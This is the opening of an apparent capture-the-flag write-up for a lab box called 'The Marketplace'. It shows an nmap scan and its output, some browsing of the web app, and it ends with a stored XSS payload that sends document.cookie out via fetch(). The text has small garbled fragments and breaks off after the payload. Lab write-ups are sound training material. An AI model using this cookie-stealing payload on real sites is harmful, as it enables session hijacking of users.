---
description: Medium |
hidden: true
---

# The Marketplace

>

> The sysadmin of The Marketplace, Michael, has given you access to an internal server of his, so you can pentest the marketplace platform he and his team has been working on. He said it still has a few bugs he and his team need to iron out.

> Can you take advantage of this and will you be able to gain root access on his server?



We start with a simple nmap scan

```actionscript-3

nmap -sCV 10.144.155.134
Starting Nmap 7.99 ( https://nmap.org ) at 2026-08-14 11:07 -0400
Nmap scan report for 10.144.155.134
Host is up (0.31s latency).
Not shown: 997 filtered tcp ports (no-response)
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 c8:3c:c5:62:65:eb:7f:5d:92:24:e9:3b:11:b5:23:b9 (RSA)
|   256 06:b7:99:94:0b:09:14:39:e1:7f:bf:c7:5f:99:d3:9f (ECDSA)
|_  256 0a:75:be:a2:60:c6:2b:8a:df:4f:45:71:61:ab:60:b7 (ED25519)
80/tcp    open  http    nginx 1.19.2
|_http-server-header: nginx/1.19.2
| http-robots.txt: 1 disallowed entry 
|_/admin
|_http-title: The Marketplace
32768/tcp open  http    Node.js (Express middleware)
|_http-title: The Marketplace
| http-robots.txt: 1 disallowed entry 
|_/admin
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

```

Key findings:

* Port 22 - OpenSSH 7.6p1&#x20;
* Port 80 - nginx 1.19.2 . This also has a disallowed entry `/admin`
* Port 32768 (filenet-tmsilenet-tms) -  Node.js (Express middleware)&#x20;

It also ho

Immediately we visit port 80&#x20;

<figure><img src="../.gitbook/assets/image (2).png" alt=""><figcaption></figcaption></figure>

This is the a login page and a sign-up page. And apart from Michael,, Jake we have another user jake.

If we click the product, we find additional information for reporting listing to admin

<figure><img src="../.gitbook/assets/image (3).png" alt=""><figcaption></figcaption></figure>

Clicking the hyperlink we get directed to a login page

<figure><img src="../.gitbook/assets/image (4).png" alt=""><figcaption></figcaption></figure>

When we try to visit the admin page we get an error

<figure><img src="../.gitbook/assets/image (5).png" alt=""><figcaption></figcaption></figure>

I go back to home page and sign up and log in successfully

<figure><img src="../.gitbook/assets/image (6).png" alt=""><figcaption></figcaption></figure>

The New listing section has input fields so i try XSS

```angular-ts
<script>fetch('http://10.144.155.134/steal?cookie=' + document.cookie)</script>Hello
```

